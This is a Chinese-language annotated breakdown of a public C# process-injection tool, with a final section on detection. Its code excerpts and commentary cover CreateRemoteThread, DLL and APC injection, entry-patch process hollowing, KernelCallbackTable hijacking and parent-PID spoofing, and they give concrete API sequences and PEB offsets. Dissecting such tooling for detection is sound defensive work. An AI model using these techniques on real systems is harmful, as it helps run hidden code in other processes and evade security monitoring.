# ProcessInjection（C#）：五种注入与 PPID 伪造——逐段拆解

- 上游位置：`ProcessInjection/`，<https://github.com/3xpl01tc0d3r/ProcessInjection> 提交 `2fec1c56b0a956b17c81f9b5f2fb12664ea6bf9d`，许可 GPL-3.0（`ProcessInjection/LICENSE`），取得日期 2026-12-21。
- 对应原文：[上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/CreateRemoteThread.cs](../上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/CreateRemoteThread.cs)（56 行）、[APCQueue.cs](../上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/APCQueue.cs)、[DLLInjection.cs](../上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/DLLInjection.cs)、[ProcessHollowing.cs](../上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/ProcessHollowing.cs)（330 行）、[KernelCallBackTable.cs](../上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/KernelCallBackTable.cs)（165 行）、[PPIDSpoofing.cs](../上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/PPIDSpoofing.cs)（95 行）、[Win32API.cs](../上游原文/ProcessInjection/ProcessInjection/PInvoke/Win32API.cs)。
- 代码围栏为上游节选，行号指原文行号。本库未编译、未运行。

## 1. 项目结构

README 描述该项目支持 5 种注入（Vanilla `CreateRemoteThread`、DLL 注入、Process Hollowing、APC Queue、KernelCallbackTable），4 种 shellcode 格式（base64/hex/c/raw）、4 种调用方式（P/Invoke、D/Invoke、Direct Syscalls、Indirect Syscalls）、3 种规避（Parent PID Spoofing、XOR、AES）。本库归档的是 `ProcessInjection/PInvoke/Injection/*.cs` 的 P/Invoke 版本与 `PPIDSpoofing.cs`。

## 2. `CreateRemoteThread`（`CreateRemoteThread.cs`）

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/CreateRemoteThread.cs:13-39（节选）
public static void CodeInject(int pid, byte[] buf) {
    hProcess = Win32API.OpenProcess(ProcessAccess.All, false, pid);         // 【注】L20 需要 PROCESS_ALL（含 VM_OPERATION/VM_WRITE/CREATE_THREAD）
    rMemAddress = Win32API.VirtualAllocEx(hProcess, IntPtr.Zero, (uint)buf.Length,
        MemAllocationType.MEM_RESERVE | MemAllocationType.MEM_COMMIT, MemoryProtection.PAGE_EXECUTE_READWRITE); // 【注】L23 RWX
    Win32API.WriteProcessMemory(hProcess, rMemAddress, buf, (uint)buf.Length, out _); // 【注】L26 写 shellcode
    hRemoteThread = Win32API.CreateRemoteThread(hProcess, IntPtr.Zero, 0, rMemAddress, IntPtr.Zero, 0, out _); // 【注】L30
    Win32API.CloseHandle(hRemoteThread);                                    // 【注】L31 未等待线程（L38 WaitForSingleObject 被注释掉）
    Win32API.CloseHandle(hProcess);                                         // 【注】L39
}
```

这是 Vanilla 注入的最小实现。特征：`VirtualAllocEx(RWX)` → `WriteProcessMemory` → `CreateRemoteThread(start=RWX)`。`PPIDCodeInject`（`:48`）是同流程加父进程伪造的变体。

## 3. `DLLInjection`（`DLLInjection.cs`）

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/DLLInjection.cs:13-40（节选）
public static void DLLInject(int pid, byte[] buf) {
    hProcess = Win32API.OpenProcess(ProcessAccess.All, false, pid);            // 【注】L20
    loadLibraryAddr = Win32API.GetProcAddress(Win32API.GetModuleHandleA("kernel32.dll"), "LoadLibraryA"); // 【注】L22
    rMemAddress = Win32API.VirtualAllocEx(hProcess, IntPtr.Zero, (uint)buf.Length, ... PAGE_READWRITE? // 【注】L25（按代码为 RWX/页面保护常量）
    Win32API.WriteProcessMemory(hProcess, rMemAddress, buf, (uint)buf.Length, out _); // 【注】L28 写 DLL 路径字符串
    hRemoteThread = Win32API.CreateRemoteThread(hProcess, IntPtr.Zero, 0, loadLibraryAddr, rMemAddress, 0, out _); // 【注】L32 以路径为参数
}
```

用 `CreateRemoteThread` 调 `LoadLibraryA(dll路径)` 是最经典、也最容易触发遥测的注入：远程线程起始地址是 `kernel32!LoadLibraryA`（而不是私有内存），`LoadLibrary` 的映像加载事件里会出现该 DLL 的路径。与之对比，反射加载（sRDI/ReflectiveDLLInjection）会用私有内存起始地址。

## 4. `APCQueue`（`APCQueue.cs`）

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/APCQueue.cs:14-40（节选）
public static void APCInject(int pid, int threadid, byte[] buf) {
    hProcess = Win32API.OpenProcess(ProcessAccess.All, false, pid);            // 【注】L20
    rMemAddress = Win32API.VirtualAllocEx(..., PAGE_EXECUTE_READWRITE);        // 【注】L23
    Win32API.WriteProcessMemory(hProcess, rMemAddress, buf, ...);              // 【注】L26
    tHandle = Win32API.OpenThread(ThreadAccess.THREAD_ALL, false, threadid);  // 【注】L29
    Win32API.QueueUserAPC(rMemAddress, tHandle, IntPtr.Zero);                  // 【注】L31 把 shellcode 地址挂入目标线程 APC 队列
    Win32API.ResumeThread(tHandle);                                            // 【注】L33 促使目标线程尽快进入可警报等待态
}
```

`QueueUserAPC` 本身不立即执行，线程必须进入可警报状态才会调度 APC（`SleepEx`、`WaitForSingleObjectEx`、`MsgWaitForMultipleObjectsEx` 等）。因此常见变种是向**全部线程**排队（此处只收一个 `threadid`），以及先 `SuspendThread` 再排队、`ResumeThread` 的 Early Bird 式做法。`ResumeThread` 对已在运行的线程并不触发 APC，但如果线程正被挂起（新建/挂起态），则下一次执行会先跑 APC。检测点是 `QueueUserAPC`/`NtQueueApcThread`（ETW-TI 有 `Thread/APC` 相关事件）。

## 5. `ProcessHollowing`（`ProcessHollowing.cs`，330 行）

字段（`:22-31`）：`section_`（section 句柄）、`localmap_`/`remotemap_`（本地/远程映射基址）、`localsize_`/`remotesize_`、`pModBase_`、`pEntry_`。常量在 `:32-41`，辅助 `round_to_page`（`:56-63`）、`nt_success`（`:67-70`）。

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/ProcessHollowing.cs:78-90（节选）
public static PROCESS_INFORMATION StartProcess(string binaryPath) {
    // 【注】CreateProcess(binaryPath, null, ..., CREATE_SUSPENDED, ..., out pInfo)
    //       L80/L84 以挂起态起一个合法程序（承载“外壳”）
}
```

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/ProcessHollowing.cs:95-139（节选）
CreateSection(...)  // 【注】L101 ZwCreateSection(PAGE_READWRITE_EXECUTE, SEC_COMMIT) —— 注意不是 SEC_IMAGE
MapSection(procHandle, protect, addr) // 【注】L106 两边各 NtMapViewOfSection 同一 section：本地 view 写数据，远程 view 作为 payload 区
SetLocalSection(); CopyShellcode();   // 【注】L115-139 把 shellcode 拷进本地 view
```

这不是经典“UnmapViewOfSection + VirtualAllocEx + WriteProcessMemory + 改入口”的 hollowing，而是本节选里较现代的**section 映射式**：创建一个 RWX 的 `SEC_COMMIT` section，分别映射到本地与目标进程（远程映射地址 `:106-113`），把 shellcode 写入本地视图（对远程视图可见），然后改入口点补丁并 `ResumeThread`。实现上仍保留了 `ZwUnmapViewOfSection`（`:298`），用于解除原映像映射。

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/ProcessHollowing.cs:141-217（节选）
BuildEntryPatch()   // 【注】L141-183 为入口点构造跳板：
                    //   x86: mov eax, <shellcode>; jmp eax（B8+r32+FF E0，L154-160）
                    //   x64: mov rax, <shellcode>; jmp rax（48 B8+r64+FF E0，L161-179）
GetEntryFromBuffer // 【注】L185-217 从 PE 缓冲读 e_lfanew@0x3c、entry = opthdr+0x10
```

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/ProcessHollowing.cs:219-288（节选）
FindEntry(...) // 【注】L219-253
    ZwQueryInformationProcess(..., 0 /*ProcessBasicInformation*/, ...);          // 【注】L224 拿 PEB 地址
    peb->ImageBaseAddress（x86 PEB+8 / x64 PEB+16）                             // 【注】L229-236
    ReadProcessMemory 读远程入口点                                              // 【注】L240/L249
MapAndStart(...) // 【注】L255-288
    MapSection(...)                                                              // 【注】L258
    WriteProcessMemory(入口, entryPatch)                                         // 【注】L272
    ReadProcessMemory 读回 1024 字节校验                                         // 【注】L283
    ResumeThread                                                                // 【注】L285
```

入口补丁的优势：不更改 PEB 里的 `ImageBaseAddress`，只把 `AddressOfEntryPoint` 处的几字节改成“跳到 shellcode”。进程其余部分仍是原程序的合法映像，检测上要看入口页是否被写、以及被写后是否跳到非映像地址。

`ProcHollow`（`:302-312`）串起上述流程，`PPIDProcHollow`（`:316-328`）是加 `ParentSpoofing` 的版本。

## 6. `KernelCallbackTable`（`KernelCallBackTable.cs`，165 行）

`KernelCallbackTable` 位于 PEB（x64 偏移 `0x58`）：它是 `user32` 回调（`WM_COPYDATA` 等）的分发表。思路：复制原表到新内存、把其中一个槽（`__fnCOPYDATA`）改成 shellcode 地址、把 PEB 的指针改成新表，然后给该进程的窗口发一条 `WM_COPYDATA` 触发。

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/KernelCallBackTable.cs:35-158（节选）
FindWindowByProcessId(pid)        // 【注】L18-33 EnumWindows + GetWindowThreadProcessId 找到目标窗口
CreateProcess(processPath, ... CREATE_NEW_CONSOLE)  // 【注】L42 起一个带窗口的进程
WaitForInputIdle(...)             // 【注】L53 等其窗口就绪
hProcess = OpenProcess(ProcessAccess.All, false, pid);   // 【注】L66
ZwQueryInformationProcess(..., 0, &pbi)                  // 【注】L73 取 PEB
ReadProcessMemory(pbi.PebBaseAddress, peb)               // 【注】L89 读 PEB
ReadProcessMemory(peb.KernelCallbackTable, oldTable)     // 【注】L104 读原表
rMemAddress = VirtualAllocEx(hProcess, ..., PAGE_EXECUTE_READWRITE); // 【注】L117 shellcode
WriteProcessMemory(hProcess, rMemAddress, buf, ...)      // 【注】L120
newKCT = VirtualAllocEx(hProcess, ..., MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE); // 【注】L126 新表
kct = oldTable; kct.__fnCOPYDATA = rMemAddress;          // 【注】L128 改槽
WriteProcessMemory(hProcess, newKCT, kct, ...)           // 【注】L136 写新表
pebKCTOffset = IntPtr.Add(pbi.PebBaseAddress, 0x58);     // 【注】L141 x64 的 KernelCallbackTable 偏移
WriteProcessMemory(hProcess, pebKCTOffset, newKCT, ...)  // 【注】L142 改 PEB 指针
SendMessage(hWindow, WM_COPYDATA, hWindow, ref cds)      // 【注】L152-158 dwData=1、cbData、lpData；触发 __fnCOPYDATA
```

注意 `pebKCTOffset` 硬编码 `0x58` 是 **x64** 的偏移；x86 是 `0x2C`。该技术依赖目标进程有窗口消息循环，且 `__fnCOPYDATA` 槽被调用时参数是 `(hwnd, msg, wParam, lParam)`——shellcode 需自行兼容这个调用约定（此处直接放 shellcode，要求它不依赖寄存器参数或自行处理）。检测上，`WM_COPYDATA` 跨进程发送与 `ReadProcessMemory`/`WriteProcessMemory` 改 PEB 偏移是观测点；内核态 `NtUserMessageCall`/`SendMessage` 的跨进程窗口消息也能被 ETW 捕获。

## 7. `PPIDSpoofing`（`PPIDSpoofing.cs`）

```csharp
// 原文：上游原文/ProcessInjection/ProcessInjection/PInvoke/Injection/PPIDSpoofing.cs:41-93（节选）
public static void ParentSpoofing(string childPath, int ppid, ...) {
    SearchForPPID(ppid) // 【注】L16-39：找同 session 的进程
    InitializeProcThreadAttributeList(..., 1, ...)          // 【注】L52/L54 两次调用（第一次算大小）
    OpenProcess(PROCESS_CREATE_PROCESS | PROCESS_DUPLICATE_HANDLE, ...)  // 【注】L56 打开“假父进程”
    WriteIntPtr(attrList, parentHandle)                     // 【注】L60 把父句柄放进属性缓冲
    UpdateProcThreadAttribute(attrList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...) // 【注】L62
    CreateProcess(childPath, null, ..., CREATE_SUSPENDED | EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
                  ..., ref siEx, out pInfo)                // 【注】L75 STARTUPINFOEX 带属性
}
```

`PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` 让新进程的父 PID 与继承句柄来自伪造的父进程，用于干扰基于父子进程树的检测。真实创建者（本进程）仍会在内核 `ProcessCreate` 审计事件里，但 `InitiatingProcessId` 与 `ParentProcessId` 的语义需要区分；Sysmon 的 `ParentProcessId`/`ParentImage` 会显示伪造值，而 `CreatorProcessId` 类字段（若采集）可能暴露真实创建者。

## 8. 检测视角

- **公共特征**：对目标进程的 `OpenProcess(PROCESS_ALL)`、`VirtualAllocEx(RWX)`、`WriteProcessMemory`、`CreateRemoteThread`；`QueueUserAPC`；`SetThreadContext`/`SuspendThread`；“入口点被改写 + 跳向非映像地址”的 `ProcessHollowing`；`KernelCallbackTable` 的 PEB 改写与跨进程 `SendMessage`；`PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` 的 `CreateProcess`。
- **盲区**：纯 P/Invoke 的 C# 代码在 .NET 运行时里执行，托管层事件（`Microsoft-Windows-DotNETRuntime`）不记录 P/Invoke 目标参数；`VirtualAllocEx` 后的页权限变化可能只在 ETW-TI 的 `NtProtectVirtualMemory` 有迹可循。D/Invoke 与 Direct/Indirect Syscalls 版本会绕开用户态钩子，需依赖内核态 ETW-TI/EDR 回调。
- **易错点**：`KernelCallbackTable` 偏移 `0x58` 只对 x64 成立；`QueueUserAPC` 必须等线程进入可警报等待；`ProcessHollowing` 的 entry patch 校验 `ReadProcessMemory` 读回值以确认写入成功（`ProcessHollowing.cs:283`）；`CreateRemoteThread` 到 `LoadLibraryA` 的注入在目标已经加载过该 DLL 时不会再次加载（`LoadLibrary` 引用计数 +1，但无新模块事件）。
